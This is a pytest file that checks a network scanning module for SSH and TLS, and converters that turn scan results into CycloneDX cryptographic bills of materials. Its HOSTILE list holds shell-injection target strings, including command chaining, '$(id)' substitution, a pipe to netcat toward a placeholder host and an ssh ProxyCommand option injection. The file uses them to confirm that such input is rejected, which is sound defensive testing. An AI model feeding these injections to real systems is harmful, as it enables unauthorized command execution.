"""Safety tests for tor/vector_network/main.py and the SSH CBOM converter.

All external programs are mocked; nothing here touches the network.
"""
import json
import os
import subprocess
from pathlib import Path
from unittest import mock

import pytest

from tor.vector_network import main as nmain
from tor.vector_network import zgrab2_to_cbom as z2c

DATA = Path(__file__).parent / "data"

HOSTILE = [
    "example.com; touch /tmp/pwned",
    "example.com && id",
    "$(id)",
    "`id`",
    "a.com | nc evil 1",
    "-oProxyCommand=id",
    "host name",
    "host\nid",
    "a.com'; id; '",
    "",
]


def test_no_shell_true_in_network_package():
    for py in Path(nmain.__file__).parent.glob("*.py"):
        assert "shell=True" not in py.read_text(encoding="utf-8"), py.name


@pytest.mark.parametrize("target", HOSTILE)
def test_hostile_targets_rejected_before_any_process(target):
    with mock.patch.object(subprocess, "run") as run_, mock.patch.object(subprocess, "Popen") as popen:
        with pytest.raises(SystemExit):
            nmain.scan_ssh(target, 22)
        with pytest.raises(SystemExit):
            nmain.scan_tls(target, 443)
        assert nmain.run("ssh", 22, target) == 1
        assert nmain.run("tls", 443, target) == 1
    run_.assert_not_called()
    popen.assert_not_called()


def test_ssh_target_goes_to_stdin_not_command_line(tmp_path):
    out = tmp_path / "lab_example_test_ssh_scan.json"

    def fake_run(args, **kw):
        assert kw["shell"] is False
        assert isinstance(args, list)
        assert kw["input"] == "lab.example.test\n"
        assert "lab.example.test" not in " ".join(args)
        out.write_text("{}")
        return subprocess.CompletedProcess(args, 0, "", "")

    with mock.patch.object(subprocess, "run", side_effect=fake_run):
        assert nmain.scan_ssh("lab.example.test", 22, str(tmp_path)) == str(out)


def test_tls_uses_argument_list_without_shell(tmp_path, monkeypatch):
    fake_testssl = tmp_path / "testssl.sh"
    fake_testssl.write_text("#!/bin/sh\n")
    monkeypatch.setattr(nmain, "TESTSSL_PATH", str(fake_testssl))
    proc = mock.MagicMock()
    proc.wait.return_value = 0
    seen = {}

    def fake_popen(args, **kw):
        seen["args"], seen["kw"] = args, kw
        Path(args[2]).write_text("[]")
        return proc

    with mock.patch.object(subprocess, "Popen", side_effect=fake_popen):
        nmain.scan_tls("lab.example.test", 8443, str(tmp_path))
    assert isinstance(seen["args"], list)
    assert seen["kw"]["shell"] is False
    assert seen["args"][-1] == "lab.example.test:8443"


def test_converter_runs_without_shell(tmp_path):
    scan = tmp_path / "x_ssh_scan.json"
    scan.write_text("{}")
    with mock.patch.object(subprocess, "run") as run_:
        run_.return_value = subprocess.CompletedProcess([], 0, "ok\n", "")
        nmain._run_cbom_converter("zgrab2_to_cbom.py", str(scan))
    args, kw = run_.call_args
    assert isinstance(args[0], list) and kw["shell"] is False


def test_sessions_are_isolated(tmp_path):
    a = nmain.create_session_dir(str(tmp_path), "ssh", "lab.example.test", 22)
    b = nmain.create_session_dir(str(tmp_path), "ssh", "lab.example.test", 22)
    assert a != b and os.path.isdir(a) and os.path.isdir(b)
    meta = json.load(open(os.path.join(a, "session.json")))
    assert meta["target"] == "lab.example.test" and meta["port"] == 22


# --- SSH CBOM: CycloneDX 1.6 conformance (enums copied from bom-1.6.schema.json) --------------
PRIMITIVES = {"drbg", "mac", "block-cipher", "stream-cipher", "signature", "hash", "pke", "xof", "kdf",
              "key-agree", "kem", "ae", "combiner", "other", "unknown"}
FUNCTIONS = {"generate", "keygen", "encrypt", "decrypt", "digest", "tag", "keyderive", "sign", "verify",
             "encapsulate", "decapsulate", "other", "unknown"}
ALGO_KEYS = {"primitive", "parameterSetIdentifier", "curve", "ellipticCurve", "executionEnvironment",
             "implementationPlatform", "certificationLevel", "mode", "padding", "cryptoFunctions",
             "classicalSecurityLevel", "nistQuantumSecurityLevel"}


@pytest.fixture(scope="module")
def cbom():
    data = json.load(open(DATA / "zgrab2_ssh_sample.json"))
    return z2c.generate_cbom(z2c.parse_zgrab2_ssh(data))


def test_ssh_cbom_algorithm_properties_are_schema_valid(cbom):
    for c in cbom["components"]:
        ap = c["cryptoProperties"].get("algorithmProperties")
        if not ap:
            continue
        assert set(ap) <= ALGO_KEYS, (c["name"], set(ap) - ALGO_KEYS)
        assert ap.get("primitive", "other") in PRIMITIVES, (c["name"], ap.get("primitive"))
        assert set(ap.get("cryptoFunctions", [])) <= FUNCTIONS, (c["name"], ap["cryptoFunctions"])


def test_ssh_cbom_references_resolve_and_are_preserved(cbom):
    refs = {c["bom-ref"] for c in cbom["components"]}
    assert len(refs) == len(cbom["components"])
    deps = cbom["dependencies"]
    assert deps, "primitive relationships must be kept as dependencies[]"
    for d in deps:
        assert d["ref"] in refs and set(d["dependsOn"]) <= refs
    names = {c["name"] for c in cbom["components"]}
    assert {"curve25519-sha256", "nistp256"} <= names
    proto = [c for c in cbom["components"] if c["cryptoProperties"]["assetType"] == "protocol"][0]
    for suite in proto["cryptoProperties"]["protocolProperties"]["cipherSuites"]:
        assert set(suite["algorithms"]) <= refs
    hk = [c for c in cbom["components"] if c["name"] == "Server Host Key"][0]
    assert hk["cryptoProperties"]["relatedCryptoMaterialProperties"]["algorithmRef"] in refs


def test_ssh_cbom_mac_details_moved_to_properties(cbom):
    etm = [c for c in cbom["components"] if c["name"].endswith("-etm@openssh.com") or "etm" in c["name"]]
    assert etm
    assert any(p["name"] == "ssh.mac.etm" and p["value"] == "true"
               for c in etm for p in c.get("properties", []))


# --- TLS CBOM: same CycloneDX 1.6 conformance ----------------------------------------------
from tor.vector_network import testssl_to_cbom as t2c  # noqa: E402


@pytest.fixture(scope="module")
def tls_cbom():
    data = json.load(open(DATA / "testssl_tls_sample.json"))
    return t2c.generate_cbom(t2c.parse_testssl_json(data), "lab.example.test", "443")


def test_tls_cbom_schema_valid_and_refs_preserved(tls_cbom):
    refs = {c["bom-ref"] for c in tls_cbom["components"]}
    for c in tls_cbom["components"]:
        ap = c["cryptoProperties"].get("algorithmProperties")
        if ap:
            assert set(ap) <= ALGO_KEYS, (c["name"], set(ap) - ALGO_KEYS)
            assert ap.get("primitive", "other") in PRIMITIVES
            assert set(ap.get("cryptoFunctions", [])) <= FUNCTIONS
        cp = c["cryptoProperties"].get("certificateProperties")
        if cp:
            assert "keyUsage" not in cp
            assert cp["signatureAlgorithmRef"] in refs and cp["subjectPublicKeyRef"] in refs
            assert any(p["name"] == "tls.cert.keyUsage" for p in c["properties"])
    for d in tls_cbom["dependencies"]:
        assert d["ref"] in refs and set(d["dependsOn"]) <= refs
    assert any(c["name"] == "X25519MLKEM768" for c in tls_cbom["components"])
